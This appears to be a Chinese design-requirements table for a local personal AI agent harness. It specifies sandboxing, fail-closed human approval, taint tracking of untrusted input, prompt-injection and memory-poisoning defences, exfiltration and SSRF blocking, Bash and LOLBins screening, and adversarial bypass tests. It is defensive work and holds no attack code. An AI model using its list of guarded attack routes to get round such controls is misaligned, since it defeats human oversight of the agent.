| `PA-SEC-05` | 副作用工具模型无感四级幂等（`none`/`state_check` 含 `edit` 预期哈希与 `apply_note_changeset`/`fs_manage` 逐项 CAS、`uncertain` `write`/`edit` 重跑短路刷新 `FileStateTracker`/`ledger_only`/`external_key`）与 `state.sqlite` `tool_idempotency_ledger` 账本（1A 建表记账并排除 `stopReason === "length"` 截断批次，1B 跨进程恢复启用且崩溃 `in_flight` 收敛 `uncertain` 禁自动重放、由 §6 恢复入口人工跳过或重跑，Headless 报 `IDEMPOTENCY_UNCERTAIN`）；Windows Docker 断网只读沙箱（含 `.git` 只读挂载）与无 Docker 场景 B 宿主受控降级（`TLS-009`/`NFR-003`） | 1A / 1B（`external_key` 留二期） | §3.5 / §4.1 / §4.5 / §5.1 / §5.3 | CAS/账本防重入、`edit` 预期哈希、`uncertain` 恢复入口与短路刷新单测 + 容器 `.git` 只读与降级实测 |
| `PA-ASY-01` | 会话内安全打断占位符、队列编号补充、`monitor_shell` 与跨进程任务检查点恢复（`ORC-003`/`UX-005`） | 1B | §6 | 中断协议合法性、队列与重启恢复单测 |
| `PA-EVAL-01` | RAG 消融评估（初始门槛）、E2E/轨迹前缀回归集（`Pass^3`）、异源 Judge Veto、Trace 与 `/feedback` | 1C | §7 | 自动化评估流水线 + 回归验证 |
| `PA-EVO-01` | 数据隔离契约、手动 `/evolve` 离线三类提案、不可自改可信根与产物激活率跟踪 | 1C | §8–§9 | 数据契约、可信根拦截与回归验证 |
| `PA-NFR-01` | 离线 Mock 测试、留存期清理、纯键盘 TUI 与 `pi` 版本锁定升级回归（`NFR-007~010`/`SEC-011`） | 1A–1C | §11.1 | 无网单测 + 清理验证 + 升级回归清单 |
| `PA-RUN-03` | `todo` 按 `taskId` 隔离、`parentRunId` 续跑继承未结 `taskId` 与全项验收、`verify_cmd` 标完成时同步执行自纠与写后回归复跑、`verify: "human"` 跨轮更新、`cancelled_todo` 与 `completed` 前逐条核对、开启新 `taskId` 时旧任务未完成条目由 Harness 收口为 `superseded` | 1A | §1.4 | 未满足条件/模型取消/续跑漏检（含超预算、中止、崩溃后续跑）拒绝 `completed`、`superseded` 收口与 `cancelled_by` 区分、安全边界单测 |
| `PA-RUN-04` | Headless 脚本模式（print/JSON/RPC）、无人值守审批 fail-closed 与退出码 | 1C | §6 | CLI 模式单测 + 审批拒绝验证 |
| `PA-RUN-05` | 优先同模型 `/thinking`（兼容 `/model`）切换思考/参数兼容、1A 公共 `ollama-client.ts` 与 `OLLAMA_MAX_LOADED_MODELS >= 2`、`session_shutdown` 按 `reason` 分流显存释放、4 级调度器、辅助模型确定性路由、前后台 429 独立退避让路、配置损坏诊断放行/工作区禁覆安全根与窗口/价格表配置 | 1A | §1.5–§1.6 | 路由、调度让路、分流释显存、代理绕过与配置校验单测 |
| `PA-RUN-06` | 语义动作配额（`ActionBudget`）：订阅 `intent:sync:budget` 与无弹窗单向棘轮（含 `limit: 0` 禁令）、`scope: 'run'` 沿追问链继承、工具级计次、两级快筛语义裁判（复用 `ollama-client.ts`）、并发 `inFlight` 硬拦截、按 `event.isError` 成功计次、裁判失败分流（fail-closed）、手动禁令跨分支保留、自适应 TUI 状态栏与 `/budget` | 二期 | §2.3 | 棘轮/追问继承/快筛/并发穿透/fail-closed/分支与手动禁令/UI 切换单测 |
| `PA-RUN-07` | 前置意图识别中枢（`intent-router`）：单次本地 `qwen3-4b` 推理（复用 1A `ollama-client.ts`）、`pi.events` 同步屏障（1200ms/1500ms、无黏性状态、收窄 `fast_path` 仅审模板/Skill 参数）、异步 `memory_write` 旁路（逻辑 `OR` 合并 `untrustedExternalInput`、按 `entry_id` 防复扫）、原文本长粘贴截断、客户端 $\le 1,750$ 预算、降级告警、`/intent` 与 Bad Case 采集 | 1B | §1.5 / §2.3 | 解耦/防注入/召回率（$\ge 90\%$）与误伤率（$\le 5\%$）/延迟降级单测 |
| `PA-CTX-04` | 解耦式回退（方案 C+ 增强）：**1A** 落地 `state/backups/` 写前快照（$> 20\text{MB}$ 升层 3）+ 按文件单步倒序 `/undo-edit`（排除 `knowledge/`、分离 `undo`/`redo` 槽防乒乓）+ 持久化 `FileStateTracker` 漂移感知与 `FILE_STALE_READ` 拦截；**1B** 补仿 Claude Code 的当前分支历史轮次列表 | 1A / 1B | §2.1 | 按文件单步回退/分离 redo/新建撤销/大文件升层 3/哈希冲突/分支与重启漂移拦截单测 |
| `PA-CTX-05` | 回答引用锚点（统一路径别名/归一化标题/页码及 `#p12-14` 范围/M2 卡片/URL）基于分支 `SourceIndex` 的确定性后置校验（忽略代码块示例；后置警告仅 TUI+Trace/审计，不改写持久化助手消息） | 1A | §3.3 | 伪造引用拦截、路径别名、跨页范围、标题归一化、分支隔离与防误报单测 |
| `PA-CTX-06` | `noContextFiles: true` 接管项目级 `AGENTS.md` 并直查 `ProjectTrustStore.get(cwd) === true`（仅限已信任 `cwd`/仓库根，目录信任单真相源）、三方 Skill 同名优先级（已信任项目 > `knowledge/skills/` > 内置）、`activeSkills[]` 分支持久化与 `/skills`、自定义提示词命令（`knowledge/prompts/`）与受控用户钩子（1C，`hook_script_hashes`） | 1A / 1C | §2.2 / §3.1 | 信任门控、冲突仲裁、前缀稳定与钩子权限边界单测 |
| `PA-MEM-04` | `/setup` 分级可跳过初始化（含 `git.exe`/Git Bash/局部身份/`.gitignore`、Ollama 双模型驻留与 `python3+pymupdf` 引导、无 Docker 宿主联网告知）、指定目录首次断点续建索引（含 `_index.md`）与 `/doctor` 一键体检（含 Node/Git Bash/`python3+pymupdf`/Ollama 双模型/磁盘/`state.sqlite` 损坏重建/静态前缀明细） | 1A | §3.5 | 中断续建、损坏库重建、`/doctor` 体检单测 + 真实笔记导入实测 |
| `PA-MEM-05` | 扫描件/混合 PDF 缺失页云端 OCR（$> 10$ 页成本闸门 + `evidence/parsed_cache/` 持久缓存）与 `evidence/raw_docs/` 下 docx/pptx/html/epub/图片笔记解析入库 | 1B | §3.3 | 各格式解析、缓存命中与成本闸门单测 |
| `PA-MEM-06` | 核心用户画像全链路：无状态抽取过滤（1A 分批 + 1B 单轮按 `entry_id` 去重 + `/fork`/`/clone` 继承水位线）、防投毒硬闸门（单轮 `hasExternalSource` 与逻辑 `OR` `untrustedExternalInput`）、显隐式三重切分、候选池 Top-10 粗筛与确定性晋升（含 `CLOSURE_EVENT` 联动）、有状态合并（乐观并发、`user_manual`/`locked` 保护、`suppressed.yaml` ULID `id` 防复生、`/memory undo` 单条 `mutation_id` 一致性校验）、`profile_revoke` 同步撤回、TTL/LRU 治理、快照注入（`mtime` 快检与 YAML 损坏降级）与离线评测（二期含兜底桶聚类建议槽位） | 1A（1B 接路由，1C 评测，二期聚类） | §2.1 / §3.2 / §7.2 / §11.1 | 抽取/切分/去重/晋升/合并/`undo`/`profile_revoke`/损坏降级单测 + 画像评测集（Precision $\ge 92\%$、误写 $\le 3\%$） |
| `PA-MEM-07` | M2 情景记忆演化与调度：Memory TOC 静态注入与裁剪（项目池 5 席、`project_key = null` 规则）、`memory_search`/`memory_get` 两阶段拉取与语义底线/理论上限 RRF 归一化/离线 FTS5 降级、确定性物化 Reducer（`UPDATE` 清空、`SUPERSEDE` 原子、`DELETE` 根 ID、文件序重放）、按分支与 `/fork`/`/clone` 水位线边界蒸馏（12K 分片）、`distill_jobs` 幂等队列/429 独立退避与死信隔离、`active_sessions` 租约表、后台 `bge-m3` 4–8 条/批微批接入 4 级调度器让路 | 1A | §1.5 / §2.1 / §3.1–§3.2 | TOC 裁剪/降级/原文下钻/Reducer/`/fork` 隔离/12K 分片/租约/死信队列与让路单测 |
| `PA-SEC-06` | 宿主侧外联出口管控：`tainted` 活跃分支黏性持久化（`taint_state`）与全量污染源（含全局 `security.trustedRawDocDirs` 降噪、1B `untrustedExternalInput === true`、`grep` 命中非受信任 `raw_docs`/`artifacts`、`search_knowledge` Top-K 命中非受信任 `raw_doc`、`host_git fetch/pull` 与 `clipboard(read)`）+ `/security untaint`、`/resume`/`/tree` 2MB 滚动哈希（64-bit Rabin-Karp）私有指纹回填 + 反编码偷渡与三维出站参数检查（含收窄为 $\le 300$ 字的两条降噪豁免）、全局白名单/工作区只紧不松/精确主机名分支放行（覆盖 `fetch_url`/远程 MCP/`host_git` remote 域名，黑名单报 `DOMAIN_BLOCKED`）+ `/security domain`、`fetch_url` DNS/IP 级与变形 IP SSRF 封堵及 IP 固定（含外部代理诚实边界）、及 `tainted` 自动暂停宿主免复审与只读白名单硬联动 | 1B | §4.4 | 离线 Mock DNS/HTTP 注入外传、重启滚动哈希指纹回填、编码偷渡、变形 IP SSRF、降噪豁免、`DOMAIN_BLOCKED` 与 `tainted` 联动单测 |
| `PA-SEC-07` | 云端外发通道透明告知（`/setup` 与 `/doctor` 列出启用状态与数据流向）与 1B 云端 OCR 页数成本闸门 | 1A / 1B | §3.3–§3.5 | 状态透明展示与 OCR 闸门单测 |
| `PA-SEC-08` | API Key 经 DPAPI（`-NoProfile -NonInteractive`、UTF-8/Base64 单次批量解密、`proper-lockfile`+`mtime` 刷新）加密存储、配置明文检测、Hot-Reload 生效、完整 provider 环境变量黑名单子进程剥离 | 1A | §3.4 | 明文配置拒绝、批量加解密/并发刷新与环境变量剥离单测 + 本机实测 |
| `PA-SEC-09` | 宿主机白名单工具（1A `fs_manage` 可撤销移动/删除、`host_git` 显式子命令白名单/无条件中和仓内执行配置/联网仅限已配置 remote 走层 3、`open_with_default_app` 纯白名单扩展名零 Shell 拉起及来源/`tainted`/`.md` 提级；1B `clipboard` 读写合并含 `tainted` 写提级）、无 Docker 宿主降级（Git Bash fail-closed 排除 WSL、`PYTHONUTF8=1` 编码卫生、严格只读命令白名单四前提、联网+本地读写诚实告知与脚本全文预览、`(run_id, normalized_cwd, script_file_sha256)` 本轮免复审强绑定与 4 类失效条件、进程树强杀与 10MB 捕获上限）及 Bash 词法拆解五类高危（含 `ln`/`mklink`、命令参数读红线与 `**/.git` 写硬拒、解释器内联与 `git -c`）/Windows LOLBins 拦截/MSYS 只读映射（`dynamic_path_unresolved` 提级）与 `policy_version` | 1A（`clipboard` 1B） | §3.5 / §4.5 | 宿主白名单与提级、`.git` 逃逸防护、只读白名单与降级免复审失效、进程树强杀与 $\ge 30$ 条绕过对抗离线单测 |
| `PA-EVAL-02` | 日/月长期预算（含前台与后台成本，触顶暂停新后台云端任务）与 `/cost` 汇总 | 1C | §1.4 / §7.3 | 跨会话累计与触顶拒绝/暂停单测 |
| `PA-NFR-02` | 多实例工作区写锁（`state/writer.lock`、只读入队、1A 被动接管 / 1C 自动接管）、`session_shutdown` 按 `reason` 分流释锁与 `state.sqlite` WAL/`active_sessions` 并发保护 | 1A / 1C | §3.1–§3.2 / §11.1 | 并发写入、只读拦截、租约与锁接管单测 |
| `PA-NFR-03` | 数据 `schema_version`、`/migrate` 与 `index_meta` 嵌入模型版本失效重建 | 1C（1A 预留字段） | §3.1 / §11.1 | 迁移与版本不一致重建单测 |
| `PA-MA-01` | 星型只读子 Agent、HTML 跨模态 Reviewer、子 Agent 冲突升级（`ORC-007`）与 Curator 修剪 | 二期 | §9.3 / §10 | 二期并发、冲突升级与预算隔离测试 |

---

## 附录：`pi` 底座复用与一期二次开发切入点

| 需求模块 | `pi` 现有能力（可直接复用） | 一期二次开发重点 |
|---|---|---|
| 核心循环、状态机与模型协议 | `packages/agent`、`packages/ai`、`ModelRegistry`、`/thinking`、`/model`、`RetrySettings`、`AuthStorageBackend`、`ModelRuntimeAuthOverrides`、`withFileMutationQueue` + `proper-lockfile` | 双目录模型（Deny-list 优先、统一 Windows 路径规范化与 `project_key = null`）与平铺会话重定向；封装 `TaskRun` 状态机（审批暂停计时、`parentRunId` 继承 `taskId`、`verify_cmd` 同步与回归）、1A 单次预算护栏与 `runId`/`jobId`；1A 公共 `src/runtime/ollama-client.ts`、`OLLAMA_MAX_LOADED_MODELS >= 2`、4 级调度器、`session_shutdown` 按 `reason` 分流与前后台 429 独立退避；Windows DPAPI（`-NoProfile -NonInteractive`+`proper-lockfile`）适配 `AuthStorageBackend`；跨进程文件锁薄包装 `proper-lockfile`；空闲看门狗、重复指纹与主模型故障暂停报错 |
| System Prompt 与 Skills | `packages/coding-agent/src/core/system-prompt.ts`、`resource-loader.ts`（`noContextFiles`/`agentsFilesOverride`）、`skills.ts`、`ProjectTrustStore`、`/trust`、`/skill:<name>` | `customPrompt` 替换 `pi` 默认 `preamble` 并剔除默认 `docs`，组装个人助理静态前缀骨架（6,000 Tokens 软预算）+ 注入 `<user_profile>` + 事实/推断/假设区分纪律；接管 `AGENTS.md` 加载并直查 `ProjectTrustStore.get(cwd) === true`（仅限已信任 `cwd`/仓库根）；新增笔记整理与数据处理首批 Skills；实现三方 Skill/命令同名仲裁、`activeSkills[]` 分支持久化与 `/skills` 管理；基于 `ProjectTrustStore` 叠加 1C `hook_script_hashes` 变更复核 |
| 状态栏、会话管理与 TUI | `packages/coding-agent` TUI 渲染框架、`ReadonlyFooterDataProvider`、`pi.events`（`EventBus`）、`input`/`before_agent_start`/`context`/`tool_result` 钩子、`ctx.ui.setStatus`/`setWidget`/`notify`、`pi.appendEntry()`、`session_tree`、`/session` `/name` `/export` `/import` `/tree` `/fork` `/clone` `/resume`、`SessionSelectorComponent`、`streamingBehavior: "steer" \| "followUp"` | `input` 统一搬运图片与 TUI 剪贴板临时图路径 + 展开前长粘贴判定；`before_agent_start` 冻结 `display: false` `<agent_status>`（$\le 500$ Tokens 含 P3→P1 裁剪，复用 `ReadonlyFooterDataProvider` Git 分支）+ `context` 折叠保角色交替与缓存 + `tool_result` 纯文本图片守卫；专用 `todo` 工具与实时 TODO 面板；1B 新增 `intent-router`（`pi.events` 同步屏障 1200ms/1500ms + 客户端 $\le 1,750$ 预算 + 仅审模板/Skill 参数 + `/intent`；`ActionBudget` 与 `/budget` 留二期）；保留原生 `/resume` 作全库选择器并补充 `/sessions`（按 `project_key` 搜索/逻辑归档/禁删活跃会话的级联安全删除）；基于 `steer`/`followUp` 补充 `[未处理事件 i/N]` 编号与中断占位符标记 |
| 上下文压缩与保真 | `packages/coding-agent/src/core/compaction/compaction.ts`（`isSplitTurn`）、`turn_end` / `agent_before_settle` 同步边界钩子（`CompactionEntryDraft`）、`session_before_compact`、`truncateHead`/`truncateTail`/`formatSize` | 1A 保留原生 `usage`+overflow 自动 compaction 兜底，CJK 估算器服务静态/状态/切分预算；C1 仅豁免 `read` 其余工具全覆并复用 `truncateHead`/`truncateTail` 定向落盘至 `evidence/artifacts/`（防 `bash`/`grep` 套娃）；1B C2 经 `turn_end`/`agent_before_settle` 同步触发返回 `CompactionEntryDraft`（`maxSoftTokens = 60_000`），复用 `isSplitTurn` 两级切分，补无收益 < 15% 冷却防抖、外置状态/分支持久化 `/pin`/`SourceIndex` 校验全量与展示 $\le 800$ Tokens 分离、2 次熔断器与默认字面量/排除思考块的 `search_session_history` |
| 记忆与本地混合 RAG | `parseFrontmatter` / `stripFrontmatter`、`ctx.sessionManager.getBranch()` | 实现四区目录骨架（`evidence/raw_docs/`、`knowledge/.gitignore`、`state.sqlite` 含 `active_sessions`/`runtime_flags`）、M1 核心用户画像子系统（6 槽位 YAML 含 CJK `80/30 Tokens`、损坏降级与乐观并发 / `suppressed.yaml` ULID `id` / 冷归档 / 无状态 Extractor 含 `/fork`/`/clone` 水位线、单轮 `hasExternalSource` 与 `entry_id` 去重 / 候选池 Top-10 粗筛与 `CLOSURE_EVENT` 联动 / 有状态 Merger / `/memory undo` 单条 `mutation_id` / `profile_revoke` 同步撤回 / 快照缓存）、M2 情景记忆（Git 真相源 `events/YYYY-MM.jsonl` + `index/memory_index.sqlite` FTS5/向量、`state/state.sqlite` 队列与独立分支水位线、Memory TOC 项目池 5 席、`memory_search`/`memory_get` 与理论上限 RRF 归一化、`raw_pointers` 下钻、Reducer `UPDATE` 清空/`SUPERSEDE` 原子/`DELETE` 根 ID/文件序重放、12K 蒸馏分片与 4 级调度器让路）、`/memory` 控制命令（含 `runtime_flags` 持久 `/memory off`）、`notes/` 单轮新建 $\le 3$ 篇免审、`experience/` 全程强审与 `apply_note_changeset`（TOCTOU+失败回滚）Diff 审批、BOM/UTF-8/GB18030 解码、1A `python3+pymupdf` 含混合 PDF 结构感知切分、`_index.md` 标记区自动维护、写后单文件 FTS5 同步同事务清旧向量、SQLite FTS5 中文预分词去停用词 `OR`+`bm25()` + Ollama `bge-m3`（4–8 条/批）+ Rerank（Top-6 与 `source_doc` 席位限流）混合检索与知识库工具 |
| 工具治理、视觉、安全与沙箱 | `createBashToolDefinition(BashOperations)`、`createLsToolDefinition`/`createFindToolDefinition`/`createGrepToolDefinition`、`disabledBuiltinExtensions`/`noExtensions`/`excludeTools`/`agentDir`、`executionMode: "sequential"`、`terminate: true`、`ctx.abort()`、`withFileMutationQueue`、`@earendil-works/pi-mcp`（`McpClient`/`StdioTransport`/`StreamableHttpTransport`）、`exposure: "deferred"`、`setActiveTools()`、`copyToClipboard`、`detectSupportedImageMimeTypeFromFile`/`resizeImage`/`convertToPng`、`getShellConfig`、`generateDiffString`/`renderDiff` | 1A 隔离独立 `agentDir` + `noExtensions: true` + 禁用 `pi` 内置 `powershell`/`codemode`/`mcp`/`tool-search`/`llama.cpp`，零侵入 `ToolGovernanceRegistry`（Default-Deny、9 列全量治理总表、`dependsOn` 依赖保护、静态/运行期只升不降提级 + `/tools` 分层停用）、移除 LLM 侧 `request_human_approval` 改 Harness 内部原语 `requestHumanApproval` + `request_human_input` 复用原生 `terminate: true` 与 `message_end` 预扫描收口、`read` 非文本短路指引、`fs_manage`、`profile_revoke`、`apply_note_changeset`、`host_git`（显式白名单/无条件中和仓内执行配置/联网仅限已配置 remote 走层 3）、`open_with_default_app`（含来源/`tainted`/`.md` 提级）、`tool_idempotency_ledger`（含 `edit` 预期哈希与 `uncertain` 恢复衔接）与 `approval_audits`（`runControlledCommand` 统一 `bash`/`verify_cmd`、`executionMode: "sequential"` 含 `todo`/`fs_manage`、同 `runId` 拒绝去重、`[Esc]` `ctx.abort()`、ULID 规范化参数绑定、临界区 TOCTOU 复核与脚本全文预览）、读/写四档边界（写封死 `**/.git`、扩展红线与 `.env` 降第 4 档）+ `ls`/`find`/`grep` 安全遍历覆写与 Windows 路径陷阱/硬链接诚实边界、写前快照（$> 20\text{MB}$ 升层 3）与零代码执行轻量写后校验（Node 22.13+ `stripTypeScriptTypes` 移除 `vm.Script` / 排除 Windows Store 占位的 Python `ast.parse`）、本地 Ollama Sidecar（`ollama-client.ts`、$\le 1,750$ 预算/3000ms/防注入隔离/会话缓存/截断升审/fail-closed/3 次安全熔断）、`DockerBashOperations` 沙箱适配（含 `.git` 只读挂载）与无 Docker 宿主降级（Git Bash fail-closed、严格只读命令白名单四前提、联网+本地读写告知、`(run_id, normalized_cwd, script_file_sha256)` 免复审、参数读红线/LOLBins/`ln`/`mklink`/MSYS 语义检测与 `policy_version`）；1B 增补 `web_search`（国内可用默认适配器）/`fetch_url`（受控 `saveTo` 落盘 `raw_docs/inbox/` 下载 PDF/图片、GBK 编码探测、SPA 提示、缓存与 DNS/IP/变形 IP SSRF 封堵）/`analyze_visual`（`MEDIA_LIMIT_EXCEEDED` 量化上限）/`clipboard`（读写合并含 `tainted` 写提级）/`monitor_shell` 与跨进程检查点恢复、`tainted` 活跃分支黏性（含 `security.trustedRawDocDirs` 降噪）与 `/resume` 滚动哈希指纹回填外联管控及 `/security` 命令，本地工具全量常驻保 DeepSeek Cache，仅配外部 MCP 时暴露 `tool_search` 并基于 `@earendil-works/pi-mcp`（禁声明 `sampling`/`elicitation`/`roots`）+ `exposure: "deferred"` + `setActiveTools()` 薄封装全局唯一 `mcp.json`（禁项目自动发现、1B 仅 MCP Tools、`StdioTransport({ inheritEnv: false })`）、真懒连接快照（含 `list_changed` 断连）、原始 `schema_sha256` 防 Rug Pull（含变更重置降标）+ Schema 兼容规范化、极简 MCP 能力目录（$\le 300$ Tokens）、自建轻量中英文 BM25 与人工双语 `searchKeywords`（L2 接口预留至二期）、诚实记录动态激活触发缓存重建、`/mcp` 治理与空搜熔断 |
| 自检、评估、留存与持续进化 | `packages/evals`（Docker 评估与报告骨架）、`SessionStats`、`cache-stats.ts`、`generateUnifiedPatch`/`renderDiff` | 扩展 RAG 召回率（含初始门槛）与核心画像离线评测流水线、端到端与轨迹前缀回归集、异源 LLM-as-a-Judge、本地 Trace 账本（复用 `SessionStats`/`cache-stats.ts` 口径，含前台 `runId`/后台 `jobId` 与留存清理）、离线 Mock 测试、`/feedback`、`/doctor` 体检（含配置损坏诊断放行、Git Bash、`python3+pymupdf`、双模型驻留与 `state.sqlite` 损坏重建）与 `/evolve` 离线提案工作流 |
| 通用能力补强 | print / JSON / RPC 运行模式、`AGENTS.md` 上下文文件与提示词模板（`resource-loader.ts`、`prompt-templates.ts`） | Headless 封装、解耦式回退（方案 C+：1A 写前快照 + 分离 `undo`/`redo` 的 `/undo-edit` + `FileStateTracker`；1B 历史轮次列表）、外联出口管控、云端通道透明告知、宿主机命令策略、`todo` 内置验收条件与 `verify_cmd` 安全边界、路径别名/跨页范围/仅 TUI+Trace 后置警告的引用锚点校验、schema 迁移与 `index_meta`、`/setup` 与 `/doctor`、多格式解析与长期预算 `/cost` |